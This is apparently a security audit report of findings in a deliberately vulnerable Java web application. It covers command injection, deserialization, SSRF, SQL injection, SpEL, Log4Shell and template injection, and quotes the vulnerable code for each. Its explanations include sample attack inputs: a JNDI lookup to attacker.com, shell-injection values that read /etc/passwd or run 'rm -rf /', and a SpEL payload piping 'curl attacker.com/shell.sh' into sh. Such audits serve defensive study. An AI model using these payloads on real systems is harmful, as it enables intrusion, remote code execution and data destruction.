
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure Java RMI Registry Configuration

- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-523 (Unprotected Transport of Credentials) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
```
- **Explanation**: The RMI registry is created on port 1099 without any access control or transport security. By default, `LocateRegistry.createRegistry` does not enforce authentication or encryption. An attacker with network access to this port can:
1. Enumerate and invoke exposed remote objects.
2. If the classpath of the RMI client/server is vulnerable to deserialization attacks (e.g., via gadget chains like Commons Collections), the unauthenticated RMI endpoint can be leveraged for Remote Code Execution (RCE).
3. Bind malicious objects to the registry if the registry allows re-binding or if the attacker can perform a MITM attack on the RMI communication.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
```
- **Explanation**: The `filepath` parameter is taken directly from user input and concatenated into a shell command string passed to `sh -c`. An attacker can inject arbitrary OS commands using shell metacharacters. For example, `?filepath=/tmp;cat /etc/passwd` or `?filepath=/tmp;rm -rf /` would execute the injected command with the server's privileges.

---

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
```
- **Explanation**: The `Host` HTTP header is used without sanitization in a shell command. An attacker can send a crafted `Host` header such as `hacked;cat /etc/passwd` to achieve arbitrary command execution on the server. This is especially dangerous because the `Host` header is often overlooked in input validation and can be trivially set by any HTTP client.

---

### [HIGH] Bypassable Command Injection Filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Although `SecurityUtil.cmdFilter()` is applied, the filtered result is still concatenated into a `sh -c` command string. Blacklist-based command filters are notoriously bypassable using techniques such as nested encoding, alternative shell metacharacters (`$()`, backticks, `%0a`), or obfuscation (e.g., `ca""t`, `c'a't`). The fundamental issue is that user input is passed to a shell interpreter at all — the correct fix is to avoid `sh -c` and pass arguments directly to `ProcessBuilder` without a shell.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration – Reflected Origin with Credentials

- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint reflects the attacker-supplied `Origin` header directly into the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials: true`. An attacker can host a malicious page that issues a cross-origin request to this endpoint; the browser will see the attacker's origin echoed back and allow the response (including cookies) to be read via JavaScript. This enables full theft of authenticated user data (PII returned in `info`) and any credentialed content from the application.

---

### [MEDIUM] CORS Wildcard Origin Exposure

- **File**: `src/main/java/org/joychou/controller/Cors.java:33-38`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *`, allowing any website to make cross-origin requests and read the response. While credentials are not sent with wildcard CORS, the endpoint still exposes sensitive user information (`name` and `phone`) to any origin without authentication checks, enabling data harvesting by any malicious site the victim visits.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java Deserialization of User-Controlled Cookie

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
```
- **Explanation**: The `rememberMeVul` endpoint takes a user-supplied cookie, Base64-decodes it, and directly deserializes it using a standard `ObjectInputStream` without any class filtering or integrity verification (no HMAC/signature). An attacker can craft a malicious serialized object (e.g., using `ysoserial` with a Commons-Collections gadget chain) and send it via the cookie, achieving **Remote Code Execution** on the server.

---

### [CRITICAL] Jackson Deserialization with Default Typing Enabled

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `Jackson` endpoint enables `enableDefaultTyping()` on the Jackson `ObjectMapper` and then deserializes a user-supplied `payload` parameter. With default typing enabled, Jackson uses embedded class name information in the JSON to instantiate arbitrary classes. An attacker can supply a crafted JSON payload referencing dangerous gadget classes (e.g., `com.sun.rowset.JdbcRowSetImpl` for JNDI injection) to achieve **Remote Code Execution**. This is a well-known Jackson deserialization vulnerability pattern (CVE-2017-7525 and related).

---

### [MEDIUM] Blacklist-Based Deserialization Filter Bypass

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
        try {
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
            in.close();
        } catch (InvalidClassException e) {
```
- **Explanation**: The `rememberMeBlackClassCheck` endpoint uses `AntObjectInputStream` which relies on a **blacklist** approach to block known dangerous classes during deserialization. Blacklist-based protections are inherently fragile — new gadget chains are regularly discovered, and attackers can use alternative classes not on the list to achieve RCE. Additionally, the cookie is still not integrity-protected (no HMAC), so an attacker can freely craft payloads. A **whitelist/allowlist** approach or cryptographic signing should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization of Untrusted Input (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
    @ResponseBody
    public String Deserialize(@RequestBody String params) {
        // 如果Content-Type不设置application/json格式，post数据会被url编码
        try {
            // 将post提交的string转换为json
            JSONObject ob = JSON.parseObject(params);
            return ob.get("name").toString();
        } catch (Exception e) {
            return e.toString();
        }
    }
```
- **Explanation**: The `Deserialize` endpoint takes raw, user-controlled HTTP POST body input (`params`) and passes it directly to `JSON.parseObject()` without any safeMode configuration, class allowlist, or input validation. An attacker can craft a malicious JSON payload using the `@type` field to instantiate arbitrary Java classes on the classpath. As demonstrated in the `main` method of the same file (line 32), a `TemplatesImpl` gadget payload is used to achieve **Remote Code Execution** (e.g., opening Calculator on macOS). Even without `Feature.SupportNonPublicField`, older versions of Fastjson (1.2.24–1.2.47 and earlier autoType-enabled versions) are vulnerable to well-known autoType bypass chains (e.g., via `java.lang.Class`, LRUMap, etc.) that lead to RCE. The endpoint is exposed at `/fastjson/deserialize` via POST, making it directly exploitable by any unauthenticated remote attacker.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal in File Upload

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method uses `file.getOriginalFilename()` directly to construct the file path without any sanitization. An attacker can supply a filename containing directory traversal sequences (e.g., `../../../../etc/cron.d/malicious` or `../webapp/ROOT/shell.jsp`). This allows writing arbitrary files to any location on the server's filesystem that the application process has write permissions to, potentially leading to remote code execution (e.g., by overwriting configuration files or deploying a web shell).

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
redirectAttributes.addFlashAttribute("message",
        "You successfully uploaded '" + UPLOADED_FOLDER + file.getOriginalFilename() + "'");
```
- **Explanation**: The application takes the user-supplied filename via `file.getOriginalFilename()` and concatenates it directly into a flash attribute message. If the view template (`uploadStatus.html`) renders this message without proper HTML encoding, an attacker can upload a file with a malicious name (e.g., `<script>alert(document.cookie)</script>.jpg`) to execute arbitrary JavaScript in the context of a victim's browser.

### [HIGH] Path Traversal in Picture Upload

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Similar to the first vulnerability, the `uploadPicture` method uses the unsanitized `multifile.getOriginalFilename()` to determine the save path. Although the code validates the file extension and MIME type, it does not prevent directory traversal characters (e.g., `../`) within the filename itself. An attacker can bypass the intended directory restriction and write files to arbitrary locations on the server.

### [MEDIUM] Race Condition (TOCTOU) in File Validation

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:93`
- **CWE**: CWE-367
- **Evidence**:
```java
File excelFile = convert(multifile);
// ... validation checks ...
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The application validates the file content by converting it to a temporary file (`convert`) and checking it with `ImageIO`, but then writes the original `MultipartFile` bytes to the final destination. In a multipart request, the underlying temporary storage or stream could potentially be manipulated between the validation step and the write step (Time-of-Check to Time-of-Use), or the validation logic might differ from the final write logic, allowing a malicious file to pass checks but be saved in a dangerous form.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via JWT Claim

- **File**: `src/main/java/org/joychou/controller/Jwt.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `nickname` variable is extracted from the `USER_COOKIE` JWT and returned directly in the HTTP response without any output encoding or sanitization. An attacker who can influence the content of the JWT (e.g., by forging a token if the signing key is weak, or if the application allows user-controlled claims) can inject malicious JavaScript into the response. If the browser interprets the response as HTML (which can happen due to content-type sniffing or if the response is rendered in an HTML context), the script will execute, leading to a Reflected XSS vulnerability.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI Injection via Log4j (CVE-2021-44228)

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:20
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-20 (Improper Input Validation)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` parameter is taken directly from the HTTP request (via query string or form body) and passed unsanitized to `logger.error()`. If the application uses a vulnerable version of Log4j2 (< 2.15.0), an attacker can supply a JNDI lookup string such as `${jndi:ldap://attacker.com/exploit}` as the `token` value. Log4j2 will resolve this expression, triggering a connection to the attacker-controlled LDAP/RMI server, which can return a malicious Java class. This leads to **remote code execution (RCE)** on the server. The comment on line 14 even documents the attack URL, confirming this is a known-vulnerable pattern. The attacker needs only to send a single HTTP GET request to achieve full server compromise.

### [MEDIUM] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:21
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
return token;
```
- **Explanation**: The `token` parameter is returned directly in the HTTP response body without any output encoding or sanitization. While `@RestController` defaults to `text/plain` content type (which mitigates browser rendering of HTML), if a `Content-Type` override occurs (e.g., via content negotiation, a filter, or a framework configuration change), an attacker could inject payloads like `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>` that execute in the victim's browser. This is especially risky if the endpoint is ever consumed by a frontend that renders the response as HTML.

### [LOW] Unrestricted HTTP Method on Sensitive Endpoint

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:18
- **CWE**: CWE-650 (Trust of HTTP Method Without Verification)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
```
- **Explanation**: `@RequestMapping` without a `method` attribute accepts **all** HTTP methods (GET, POST, PUT, DELETE, PATCH, etc.). This broadens the attack surface: the endpoint can be triggered via CSRF (e.g., using a `<form>` POST or even an `<img>` tag for GET), and it may bypass WAF rules or CORS policies that only restrict specific methods. The endpoint should be restricted to the minimum required method(s).

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal in `/path_traversal/vul` endpoint

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
- **Explanation**: The `filepath` parameter is taken directly from user input and passed to `getImgBase64()` without any validation or sanitization. An attacker can use directory traversal sequences (e.g., `../../../../../etc/passwd`) to read arbitrary files from the server's filesystem. The file contents are returned as a Base64-encoded string, making exfiltration trivial. This allows reading sensitive files such as `/etc/passwd`, application configuration files, source code, SSH keys, or any other file readable by the application's process user.

### [MEDIUM] Path Traversal bypass in `/path_traversal/sec` via filter evasion

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:30`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/sec")
public String getImageSec(String filepath) throws IOException {
    if (SecurityUtil.pathFilter(filepath) == null) {
        logger.info("Illegal file path: " + filepath);
        return "Bad boy. Illegal file path.";
    }
    return getImgBase64(filepath);
}
```
- **Explanation**: While this endpoint attempts to validate the path via `SecurityUtil.pathFilter()`, the underlying `getImgBase64()` method still uses the raw user-supplied `filepath` without canonicalization (e.g., `File.getCanonicalPath()`). Depending on the implementation of `pathFilter`, bypass techniques such as URL encoding (`%2e%2e%2f`), double encoding, null byte injection, or symlink attacks may circumvent the filter. The lack of canonical path validation before file access means the defense is fragile and potentially bypassable.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] QLExpress Expression Language Injection (RCE)

- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:22
- **CWE**: CWE-95 (Eval Injection) / CWE-94 (Code Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` without any sanitization, validation, or security restrictions. An attacker can submit arbitrary QLExpress expressions in the request body to achieve **Remote Code Execution**. As demonstrated in the code comments (lines 16–18), an attacker can use `java.net.URLClassLoader` to load and instantiate arbitrary remote classes, or execute system commands. The `ExpressRunner` is created with default settings, meaning no method restrictions or security policies are enforced, allowing full access to the Java runtime environment.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter from the HTTP request is passed directly to `Runtime.exec()` without any sanitization or allowlist validation. An attacker can execute arbitrary operating system commands on the server with the privileges of the application process, leading to full system compromise.

### [CRITICAL] OS Command Injection via `ProcessBuilder`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is passed directly into a shell execution array (`/bin/sh -c`). This allows an attacker to inject and execute arbitrary shell commands on the host system.

### [CRITICAL] Remote Code Execution via Script Engine Injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` parameter is formatted directly into a script string and evaluated. An attacker can break out of the string context (e.g., using `"); malicious_code; //`) to execute arbitrary Java code via the Nashorn JavaScript engine, or supply a remote URL containing malicious JavaScript.

### [CRITICAL] Remote Code Execution via SnakeYAML Deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: The `content` parameter is deserialized using `Yaml.load()` without a `SafeConstructor`. This allows an attacker to use YAML tags (e.g., `!!javax.script.ScriptEngineManager`) to instantiate arbitrary classes and execute code on the server during the deserialization process.

### [CRITICAL] Remote Code Execution via Groovy Shell Injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` parameter is evaluated directly as a Groovy script. Since Groovy has full access to the Java runtime, an attacker can execute arbitrary system commands and access sensitive data (e.g., `"rm -rf /".execute()`).

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC Statement

- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` parameter from the HTTP request is directly concatenated into the SQL query string without any sanitization or parameterization. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1`) to dump all user records including passwords, or use UNION-based injection to extract data from other tables.

---

### [CRITICAL] SQL Injection via Incorrect PreparedStatement Usage

- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built via string concatenation *before* being passed to `prepareStatement()`. No `?` placeholder is used, so the driver receives a fully-formed (and already injectable) SQL string. An attacker can inject arbitrary SQL through the `username` parameter, identical to the `Statement`-based vulnerability.

---

### [HIGH] Sensitive Data Exposure — Passwords Returned in HTTP Response

- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The endpoint returns plaintext passwords directly in the HTTP response body. Combined with the SQL injection, an attacker can trivially harvest all user credentials. Even without injection, any valid username query exposes the password in cleartext.

---

### [HIGH] SQL Injection via MyBatis Dynamic Query (Vuln01)

- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The `username` parameter is passed to a MyBatis mapper method (`findByUserNameVuln01`) which, based on the naming convention and the documented example (`' or '1'='1`), uses `${}` interpolation (string substitution) instead of `#{}` (parameterized binding). This allows an attacker to inject arbitrary SQL through the query parameter.

---

### [HIGH] SQL Injection via MyBatis Dynamic Query (Vuln02)

- **File**: `src/main/java/org/joychou/controller/SQLI.java:192`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Similar to `vuln01`, the `username` parameter is passed to a vulnerable MyBatis mapper (`findByUserNameVuln02`) that uses `${}` interpolation in a LIKE clause. An attacker can break out of the LIKE pattern and inject arbitrary SQL.

---

### [HIGH] SQL Injection via ORDER BY Clause (Vuln03)

- **File**: `src/main/java/org/joychou/controller/SQLI.java:202`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is injected directly into an ORDER BY clause via MyBatis `${}` interpolation. Since column names cannot be parameterized with `#{}`, the mapper likely uses `${}`. An attacker can inject arbitrary SQL (e.g., `id desc--` to comment out the rest, or subqueries for blind injection).

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via `URLConnection`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The endpoint accepts a user-supplied `url` parameter and passes it directly to `HttpUtils.URLConnection` without any validation or allow-listing. An attacker can supply arbitrary URLs (e.g., `file:///etc/passwd`, internal service endpoints like `http://169.254.169.254/latest/meta-data/`) to read local files or scan/access internal network resources.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `HttpURLConnection`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpURLConnection` without validation. An attacker can exploit this to make requests to internal services or read local files, bypassing network-level access controls.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `openStream`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }
        // ...
    }
```
- **Explanation**: The endpoint takes a user-supplied URL, opens a stream to it, and writes the response content directly to the HTTP response. An attacker can use `file:///etc/passwd` or other dangerous protocols to exfiltrate sensitive file contents or access internal services. The response content is fully reflected to the attacker.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `HttpAsyncClients`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpAsyncClients` without any validation. An attacker can exploit this to make requests to internal services or read local files.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `RestTemplate` (vuln1)

- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttpBanRedirects` without validation. Although redirects are banned, the initial request can still target internal services or cloud metadata endpoints.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `RestTemplate` (vuln2)

- **File**: `src/main/java/org/joychou/controller/SSRF.java:285`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttp` without validation. This endpoint follows redirects, making it even more dangerous as an attacker can use an external server that redirects to internal resources.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via Hutool `HttpUtil`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtil.get()` without any validation. An attacker can use this to make requests to internal services, cloud metadata endpoints, or other dangerous protocols.

---

### [MEDIUM] HTTP Response Header Injection via `content-disposition`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:125`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `downLoadImgFileName` is derived from the user-supplied `url` parameter. If `WebUtils.getNameWithoutExtension` or `WebUtils.getFileExtension` do not sanitize CRLF characters (`\r\n`), an attacker could inject additional HTTP headers or perform response splitting. Even if the header value is partially controlled, the lack of sanitization or encoding of the filename in the `content-disposition` header is a security weakness.

---

### [MEDIUM] DNS Rebinding Vulnerability via TOCTOU Race Condition

- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-362
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The code performs a security check (`checkSSRFWithoutRedirect`) and then makes a separate HTTP request (`HttpUtil.get`). Between the DNS resolution during the check and the actual request, an attacker controlling a DNS server can change the resolved IP (DNS rebinding). The check resolves to a safe IP, but the subsequent request resolves to an internal IP (e.g., `127.0.0.1` or `169.254.169.254`). Setting `networkaddress.cache.negative.ttl` to `0` explicitly disables DNS caching, making the race condition window wider and exploitation more reliable.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution

- **File**: `src/main/java/org/joychou/controller/SSTI.java`:37
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The application takes the user-supplied `template` parameter directly from the HTTP request and passes it to `Velocity.evaluate()`. This method parses and executes the string as a Velocity template. An attacker can inject malicious template code (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to access Java classes and execute arbitrary system commands on the server, resulting in full Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection via Unrestricted Evaluation Context

- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The user-supplied `value` parameter is passed directly into `SpelExpressionParser.parseExpression()` and evaluated with the default `StandardEvaluationContext` (implicit when no context is provided). This context allows access to all Java types and methods. An attacker can achieve **Remote Code Execution** by supplying a payload such as:
  ```
  T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwned")
  ```
  or exfiltrate data, read files, or perform any action available to the JVM process.

---

### [CRITICAL] SpEL Injection via Template Parsing with StandardEvaluationContext

- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although `TemplateParserContext` is used (requiring `#{...}` delimiters), the expression is evaluated with a `StandardEvaluationContext`, which grants full access to Java types. An attacker can inject arbitrary code using a payload like:
  ```
  #{T(java.lang.Runtime).getRuntime().exec('curl attacker.com/shell.sh | sh')}
  ```
  This results in **Remote Code Execution** on the server. The template context only changes the parsing syntax, not the security of the evaluation context.

---

